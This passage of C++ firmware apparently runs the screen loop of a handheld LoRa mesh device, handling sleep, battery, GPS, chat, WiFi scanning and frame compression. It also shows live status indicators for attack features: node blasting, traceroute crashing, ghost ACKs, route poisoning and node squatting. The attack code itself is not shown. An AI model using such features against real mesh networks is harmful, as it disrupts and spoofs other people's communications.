      battLbl, lv_color_hex(!p.charging && p.soc < 15 ? 0xff5555 : 0x50fa7b), 0);
  lv_label_set_text_fmt(battLbl, "%s%s %u%%", p.charging ? LV_SYMBOL_CHARGE : "",
                        battIcon(p.soc), p.soc);
}

void screenService() {
  static uint32_t last = 0;
  uint32_t now = millis();
  lv_tick_inc(last ? now - last : 0);  // LV_TICK_CUSTOM=0 -> feed ticks manually
  last = now;
  lv_timer_handler();

  if (s_themeReq >= 0) {  // /api/theme POST parks the flip here (UI task only)
    bool light = s_themeReq == 1;
    s_themeReq = -1;
    if (light != s_lightTheme) { s_lightTheme = light; themeSave(); themeApply(); }
  }

  // ---- auto screen-sleep ----------------------------------------------------
  // Encoder/keys/touch wake (and swallow) in their read_cbs above. Here: a
  // notification wake request (any task), the USR button (polled, not indev),
  // then dim the backlight after s_sleepMs of no input. Works on the lock
  // screen too — sleep is independent of the active page.
  if (s_wakeReq) { s_wakeReq = false; screenWake(); }
#if defined(USR_BTN)
  if (digitalRead(USR_BTN) == LOW) screenWake();  // refreshes lastInput; wakes if asleep
#endif
  // Signed diff: read_cbs (in lv_timer_handler above) may have stamped
  // s_lastInputMs a few ms AFTER `now` was captured — an unsigned subtract would
  // underflow to a huge value and sleep instantly on every input. int32 handles
  // the "just-updated, slightly ahead" case and normal wraparound.
  // Linux board: the OS/launcher owns panel power (DPMS/backlight), and auto-sleep
  // here would only eat the first key as a wake-press — so never self-sleep.
#if !HACKMESH_LINUX
  if (!s_asleep && s_sleepOn && s_sleepMs && (int32_t)(now - s_lastInputMs) >= (int32_t)s_sleepMs) {
    s_asleep = true;
    gfx.setBrightness(0);  // backlight off; LVGL keeps running underneath
#if defined(KB_BL_PIN)
    ledcWrite(KB_BL_PIN, 0);  // keyboard LED sleeps with the panel (restored on wake)
#endif
  }
#endif  // !HACKMESH_LINUX (auto-sleep disabled on Linux)
  bool wokeGrace = (int32_t)(now - s_wokeGuardUntil) < 0;  // just woke: ignore button-holds

  if (s_toast && (int32_t)(now - s_toastUntil) >= 0) toastDismiss();  // expired

  // Top-bar TX/RX + GPS indicators (global, all pages). Change-detected so the
  // bar isn't redrawn every tick (would hammer the shared SPI bus).
  static const char *lastRf = "";
  const char *rf = (now - radioLastTxMs() < 250) ? "TX" : (now - radioLastRxMs() < 250) ? "RX" : "";
  if (rf != lastRf) {
    lv_label_set_text(rfLbl, rf);
    if (rf[0] == 'T') lv_obj_set_style_text_color(rfLbl, thm(C_DANGER), 0);       // TX red
    else if (rf[0] == 'R') lv_obj_set_style_text_color(rfLbl, thm(C_ACCENT), 0);  // RX green
    lastRf = rf;
  }
  static int lastGps = -1;
  int gps = !gpsEnabled() ? 0 : (gpsFix().valid ? 1 : (((now / 500) & 1) ? 2 : 3));  // 0 off,1 lock,2/3 flash
  if (gps != lastGps) {
    lv_label_set_text(gpsLbl, (gps == 0 || gps == 3) ? "" : LV_SYMBOL_GPS);
    lv_obj_set_style_text_color(gpsLbl, lv_color_hex(gps == 1 ? 0x50fa7b : 0xffb86c), 0);  // lock green / no-lock orange
    lastGps = gps;
  }

  if (backReq) {  // Backspace (deferred): mirror the current page's Back button
    backReq = false;
    if (s_locked) { backReq = false; }  // locked: no navigation
    else
    if (s_toast) toastDismiss();  // a toast is up -> Backspace dismisses it first
    else if (s_modal) modalClose();  // a confirm modal is up -> Backspace just cancels it
    else if (chatLog && taChatText) {
      // Chat page: if focus is IN the message history (scrolling bubbles),
      // Backspace first pops focus back to the input field - only a second
      // Backspace (from the top controls) leaves the chat.
      lv_obj_t *foc = group ? lv_group_get_focused(group) : nullptr;
      if (foc && lv_obj_get_parent(foc) == chatLog) lv_group_focus_obj(taChatText);
      else if (s_backCb) s_backCb(nullptr);
      else showMenu();
    }
    else if (s_backCb) s_backCb(nullptr); else showMenu();
  }
  if (s_volTestUntil && millis() > s_volTestUntil) {  // end the volume test blip
    s_volTestUntil = 0;
    audioTone(0);
  }
#if defined(USR_BTN)
  // Track the USR1 level while LOCKED too: the button is part of the unlock
  // hold, and a stale usrPrev would read the still-held button as a fresh edge
  // right at unlock (popping the quick menu). (T-Deck has no USR button — it
  // uses the '@' keyboard hotkey instead; see kbReadCb.)
  static bool usrPrev = true;  // raw level: true = released
  bool usr = digitalRead(USR_BTN);
#endif
  if (s_locked) {  // locked: the input buttons are the unlock gesture
    bool down = digitalRead(ROTARY_PRESS) == LOW;
#ifdef USR_BTN
    if (!usr) down = true;
#endif
    if (down && !wokeGrace) {  // (a hold that just woke the screen doesn't unlock)
      if (!s_lockPressStart) s_lockPressStart = now;
      if (now - s_lockPressStart > 1200) unlockNow();
    } else s_lockPressStart = 0;
  }
#if defined(USR_BTN)
  else if (usrPrev && !usr && !bingoOverlay && !wokeGrace) openQuick(nullptr);  // edge: quick menu (toggles)
  usrPrev = usr;
#endif
  static uint32_t lastBatt = 0;
  if (now - lastBatt >= 5000 || lastBatt == 0) {  // poll the gauge every ~5s
    lastBatt = now;
    updateBattery();
  }
  powerServiceRtc();  // flush a queued RTC chip write on this (I2C-owning) task
  if (bingoOverlay && (bingoDismiss || now > bingoUntil)) {  // dismissed by input, or timed out
    lv_obj_del(bingoOverlay);
    bingoOverlay = nullptr;
    bingoDismiss = false;
  }
  static uint32_t lastDf = 0;
  if (dfRssiLbl && now - lastDf >= 250) {  // live DF readout
    lastDf = now;
    int r = dfRssi();
    uint32_t age = dfAgeMs();
    char l[40];
    if (r <= -999 || age > 20000) {
      snprintf(l, sizeof(l), "-- dBm  (waiting)");
      audioTone(0);  // nothing heard from the target -> silence
    } else {
      snprintf(l, sizeof(l), "%d dBm  (%us ago)", r, (unsigned)(age / 1000));
      audioBegin();  // lazy init on first reading
      // Dual coding over the FULL -120..0 dBm range:
      //  - PITCH: 4 octaves, log-spaced (150 Hz @ -120 -> 2400 Hz @ 0). Ears
      //    resolve pitch logarithmically, so every ~10 dB is a clear step
      //    (~4 semitones) everywhere, no dead zones.
      //  - RATE: inverse-square urgency (gap ~ 10^(-dBm/20); P = 10^(dBm/10),
      //    1/sqrt(P) ~ distance). Saturates at the ends - pitch resolves those.
      int rr = r < -120 ? -120 : (r > 0 ? 0 : r);
      int hz = (int)(150.0f * powf(2.0f, (rr + 120) * 4.0f / 120.0f));
      int off = (int)powf(10.0f, -r / 20.0f);
      if (off < 5) off = 5;
      if (off > 2000) off = 2000;
      audioPulseSquare((uint16_t)hz, 40, (uint16_t)off);
      if (dfChart && dfSeries) {  // append the reading to the live trace
        lv_chart_set_next_value(dfChart, dfSeries, r);
        lv_chart_refresh(dfChart);
      }
    }
    lv_label_set_text(dfRssiLbl, l);
    lv_obj_set_style_text_color(dfRssiLbl, lv_color_hex(r > -50 ? 0x50fa7b : (r > -80 ? 0xf1fa8c : 0xff5555)), 0);
  }
  static uint32_t lastTime = 0;
  if (timeLbl && now - lastTime >= 1000) {  // tick the GPS/Time page clock
    lastTime = now;
    char l[64];
    fmtLocalTime(l, sizeof(l));
    lv_label_set_text(timeLbl, l);
  }
  static uint32_t lastSlow = 0;
  if ((s_timeTbl || s_netTbl || s_relayCntLbl) && now - lastSlow >= 1000) {  // 1 s live status rows
    lastSlow = now;
    if (s_timeTbl) timeRows(s_timeTbl);  // GPS/Time: link / fix / position
    if (s_netTbl) netRows(s_netTbl);     // Network status: state / IP / RSSI
    if (s_relayCntLbl) {
      char l[48];
      snprintf(l, sizeof(l), "forwarded: %u", (unsigned)relayForwarded());
      lv_label_set_text(s_relayCntLbl, l);
    }
  }
  static uint32_t lastBlast = 0;
  if (blastStatus && now - lastBlast >= 400) {  // live attack-running indicator
    lastBlast = now;
    bool r = nodeBlastRunning();
    lv_label_set_text(blastStatus, r ? LV_SYMBOL_PLAY " BLASTING" : LV_SYMBOL_STOP " idle");
    lv_obj_set_style_text_color(blastStatus, r ? lv_color_hex(0x50fa7b) : thm(C_DIM2), 0);
    // Only show the button that makes sense (hidden objects are skipped in nav).
    if (blastStartBtn && blastStopBtn) {
      if (r) { lv_obj_add_flag(blastStartBtn, LV_OBJ_FLAG_HIDDEN); lv_obj_clear_flag(blastStopBtn, LV_OBJ_FLAG_HIDDEN); }
      else   { lv_obj_clear_flag(blastStartBtn, LV_OBJ_FLAG_HIDDEN); lv_obj_add_flag(blastStopBtn, LV_OBJ_FLAG_HIDDEN); }
    }
  }
  static uint32_t lastTrk = 0;
  if (trkillStatus && now - lastTrk >= 400) {  // live TR-crash indicator
    lastTrk = now;
    bool r = traceCrashRunning();
    lv_label_set_text(trkillStatus, r ? LV_SYMBOL_PLAY " CRASHING" : LV_SYMBOL_STOP " idle");
    lv_obj_set_style_text_color(trkillStatus, r ? lv_color_hex(0xff5555) : thm(C_DIM2), 0);
    if (trkillStartBtn && trkillStopBtn) {
      if (r) { lv_obj_add_flag(trkillStartBtn, LV_OBJ_FLAG_HIDDEN); lv_obj_clear_flag(trkillStopBtn, LV_OBJ_FLAG_HIDDEN); }
      else   { lv_obj_clear_flag(trkillStartBtn, LV_OBJ_FLAG_HIDDEN); lv_obj_add_flag(trkillStopBtn, LV_OBJ_FLAG_HIDDEN); }
    }
  }
  static uint32_t lastGaRpSq = 0;
  if ((gaStatus || rpStatus || sqStatus) && now - lastGaRpSq >= 400) {  // live attack indicators
    lastGaRpSq = now;
    if (gaStatus) {
      bool r = ghostAckRunning();
      lv_label_set_text(gaStatus, r ? LV_SYMBOL_PLAY " running" : LV_SYMBOL_STOP " idle");
      lv_obj_set_style_text_color(gaStatus, r ? lv_color_hex(0xff5555) : thm(C_DIM2), 0);
    }
    if (rpStatus) {
      bool r = routePoisonRunning();
      lv_label_set_text(rpStatus, r ? LV_SYMBOL_PLAY " poisoning" : LV_SYMBOL_STOP " idle");
      lv_obj_set_style_text_color(rpStatus, r ? lv_color_hex(0xff5555) : thm(C_DIM2), 0);
    }
    if (sqStatus) {
      bool r = squatRunning();
      lv_label_set_text(sqStatus, r ? LV_SYMBOL_PLAY " squatting" : LV_SYMBOL_STOP " idle");
      lv_obj_set_style_text_color(sqStatus, r ? lv_color_hex(0xff5555) : thm(C_DIM2), 0);
    }
  }
  // Node DB paging: tear the old page down SYNCHRONOUSLY here (we're in the UI
  // loop, not a widget event) then rebuild - so we never hold the old + new
  // 50-button pages at once (that OOM'd and rebooted).
  if (s_ndbRebuild) {
    s_ndbRebuild = false;
    lv_group_remove_all_objs(group);
    if (page) { lv_obj_del(page); page = nullptr; }  // sync free BEFORE rebuilding
    openNodeDb(nullptr);
  }
  // Packets page live-reload, coalesced: rebuild 500 ms after the LAST frame,
  // not per frame (a busy mesh would otherwise rebuild-storm the page).
  if (s_pktsActive && s_pktsDirtyAt && now - s_pktsDirtyAt > 500) {
    // Keep the user's place across the rebuild: group order on this page is
    // header, "Save all", the packet rows, Back (fi is in focusIdx space).
    lv_obj_t *foc = group ? lv_group_get_focused(group) : nullptr;
    int fi = -1, pos = 0;
    if (foc)
      for (lv_obj_t *o = (lv_obj_t *)_lv_ll_get_head(&group->obj_ll); o;
           o = (lv_obj_t *)_lv_ll_get_next(&group->obj_ll, o)) {
        if (o == foc) { fi = pos - (s_hdrFocus ? 1 : 0); break; }
        pos++;
      }
    if (fi >= 1 && fi <= s_pktCount) {  // focused ON a packet row = browsing:
      s_pktsDirtyAt = now;              // defer the rebuild (like chatLog) so we
    } else {                            // don't yank scroll/focus mid-browse
      s_pktsDirtyAt = 0;
      lv_group_remove_all_objs(group);
      if (page) { lv_obj_del(page); page = nullptr; }
      openPkts(nullptr);  // re-focuses row 0; restore the old spot after
      if (fi > 0) focusIdx(fi > s_pktCount + 1 ? s_pktCount + 1 : fi);  // clamp: rows may have grown
    }
  }
  // Chat log: rebuild when a new message arrives (RX or our own echo). Skip while
  // the user is focused inside the log itself (scrolling) so we don't yank focus.
  if (chatLog && chatSeq() != s_chatSeqSeen) {
    lv_obj_t *foc = lv_group_get_focused(group);
    if (!foc || lv_obj_get_parent(foc) != chatLog) {
      s_chatSeqSeen = chatSeq();
      lv_obj_clean(chatLog);
      int n = chatCount();
      char txt[200];
      lv_obj_t *last = nullptr;
      for (int i = 0; i < n; i++) {
        uint32_t from = 0;
        bool mine = false;
        if (!chatMsg(i, &from, &mine, txt, sizeof(txt))) continue;
        addChatBubble(chatLog, from, mine, txt);
        last = lv_obj_get_child(chatLog, lv_obj_get_child_cnt(chatLog) - 1);
      }
      if (last) lv_obj_scroll_to_view(last, LV_ANIM_OFF);  // auto-scroll to newest
    }
  }
  // Covert log: same rebuild-on-change poll as the chat log above.
  if (covertLog && covertSeq() != s_covSeqSeen) {
    lv_obj_t *foc = lv_group_get_focused(group);
    if (!foc || lv_obj_get_parent(foc) != covertLog) {
      s_covSeqSeen = covertSeq();
      lv_obj_clean(covertLog);
      int n = covertCount();
      char txt[200];
      lv_obj_t *last = nullptr;
      for (int i = 0; i < n; i++) {
        uint32_t from = 0;
        bool mine = false;
        if (!covertMsg(i, &from, &mine, txt, sizeof(txt))) continue;
        addChatBubble(covertLog, from, mine, txt);
        last = lv_obj_get_child(covertLog, lv_obj_get_child_cnt(covertLog) - 1);
      }
      if (last) lv_obj_scroll_to_view(last, LV_ANIM_OFF);
    }
  }
  // Chat toast: a NEW incoming message while NOT on the chat page -> notify.
  // (On-page messages render as bubbles via the block above; our own echoes
  // never toast.)
  if (!chatLog && chatSeq() != s_chatSeqToasted) {
    s_chatSeqToasted = chatSeq();
    int n = chatCount();
    if (n) {
      uint32_t from = 0;
      bool mine = true;
      char txt[200];
      if (chatMsg(n - 1, &from, &mine, txt, sizeof(txt)) && !mine) {
        char who[48], t[232];
        if (!nodeDbName(from, who, sizeof(who))) snprintf(who, sizeof(who), "!%08x", (unsigned)from);
        snprintf(t, sizeof(t), "%s: %s", who, txt);
        screenNotify(t, false);
        audioPulse(988, 90, 110);  // two-blip message beep (mute switch applies)
        s_msgBeepUntil = now + 420;
      }
    }
  }
  if (s_msgBeepUntil && now > s_msgBeepUntil) {  // end the message beep
    s_msgBeepUntil = 0;
    audioStop();
  }
  static uint32_t lastBeacon = 0;
  if (s_bingoOn && s_bingoBeacon && now - lastBeacon >= 10000) {  // direct-only NodeInfo beacon (only while BINGO is on)
    lastBeacon = now;
    hackmesh_Chat ch = hackmesh_Chat_init_zero;
    ch.action = 2;  // NODEINFO
    ch.channel = s_chatChan;
    ch.key.size = b64decode(s_chatKeyB64, ch.key.bytes, sizeof(ch.key.bytes));
    ch.direct_only = true;
    ch.low_power = s_bingoLowPwr;  // proximity beacon: reduced PA power
    postChat(ch);
  }
  if (scanPending && ddScan) {  // async WiFi scan finished? fill the dropdown
    int n = WiFi.scanComplete();
    if (n >= 0) {
      String opts = "select network";  // placeholder at index 0 so any real pick
      int shown = 0;                    // is an index change -> fires VALUE_CHANGED
      for (int i = 0; i < n && shown < 24; i++) {
        String s = WiFi.SSID(i);
        if (!s.length()) continue;  // skip hidden
        opts += "\n";
        opts += s;
        shown++;
      }
      lv_dropdown_set_options(ddScan, shown ? opts.c_str() : "(none found)");
      lv_dropdown_set_selected(ddScan, 0);
      WiFi.scanDelete();
      scanPending = false;
    } else if (n == WIFI_SCAN_FAILED || millis() - s_scanStart > 15000) {
      // Scan failed outright or starved in WIFI_SCAN_RUNNING - both happen while
      // STA is (re)connecting. Re-kick a few times, then admit defeat.
      WiFi.scanDelete();
      if (++s_scanRetries <= 4) scanKick();
      else {
        lv_dropdown_set_options(ddScan, "(scan failed - STA busy, retry)");
        scanPending = false;
      }
    }
  }
}

// RLE16 (PackBits over uint16 pixels, LE): token MSB set = run of (t&0x7f)+1
// copies of the following pixel; clear = (t)+1 literal pixels follow. Runs
// shorter than 3 pixels stay literal (not worth the token). A UI screen is
// mostly flat fills, so this takes a frame to a few KB (10x+); worst case is
// literal passthrough (+0.8%).
static size_t rle16Encode(const uint16_t *in, size_t n, uint8_t *out) {
  size_t o = 0, i = 0;
  while (i < n) {
    size_t run = 1;
    while (i + run < n && in[i + run] == in[i] && run < 128) run++;
    if (run >= 3) {
      out[o++] = 0x80 | (uint8_t)(run - 1);
      out[o++] = (uint8_t)(in[i] & 0xff);
      out[o++] = (uint8_t)(in[i] >> 8);
      i += run;
    } else {
      size_t start = i, lit = 0;
      while (i < n && lit < 128) {
        size_t r = 1;
        while (i + r < n && in[i + r] == in[i] && r < 128) r++;
        if (r >= 3) break;
        i += r; lit += r;
      }
      out[o++] = (uint8_t)(lit - 1);
      memcpy(out + o, in + start, lit * 2);
      o += lit * 2;
    }
  }
  return o;
}

// Produce one wire frame for /api/screen: snapshot the shadow under the mutex
// (a ~2 ms copy, so serving can't tear), optionally 2x box-downscale (4x less
// data), then RLE16-compress into s_rle. The returned buffer is valid until
// the next call. nullptr on failure (no screen / busy).
const uint8_t *screenShadowFrame(int *w, int *h, bool half, size_t *len) {
  if (!s_shadow) return nullptr;
  if (xSemaphoreTake(s_shadowMux, pdMS_TO_TICKS(50)) != pdTRUE) return nullptr;
  int ow, oh;
  if (!half) {
    memcpy(s_snap, s_shadow, (size_t)s_shadowW * s_shadowH * 2);
    ow = s_shadowW; oh = s_shadowH;
  } else {  // 2x2 box average in 565 channels
    ow = s_shadowW / 2; oh = s_shadowH / 2;
    for (int y = 0; y < oh; y++) {
      const uint16_t *r0 = s_shadow + (size_t)(2 * y) * s_shadowW;
      const uint16_t *r1 = r0 + s_shadowW;
      uint16_t *dst = s_snap + (size_t)y * ow;
      for (int x = 0; x < ow; x++) {
        uint32_t r = 0, g = 0, b = 0;
        const uint16_t px[4] = {r0[2 * x], r0[2 * x + 1], r1[2 * x], r1[2 * x + 1]};
        for (int i = 0; i < 4; i++) { r += (px[i] >> 11) & 31; g += (px[i] >> 5) & 63; b += px[i] & 31; }
        dst[x] = (uint16_t)(((r / 4) << 11) | ((g / 4) << 5) | (b / 4));
      }
    }
  }
  xSemaphoreGive(s_shadowMux);
  *len = rle16Encode(s_snap, (size_t)ow * oh, s_rle);
  *w = ow; *h = oh;
  return s_rle;
}

}  // namespace hm

#endif  // HAS_SCREEN
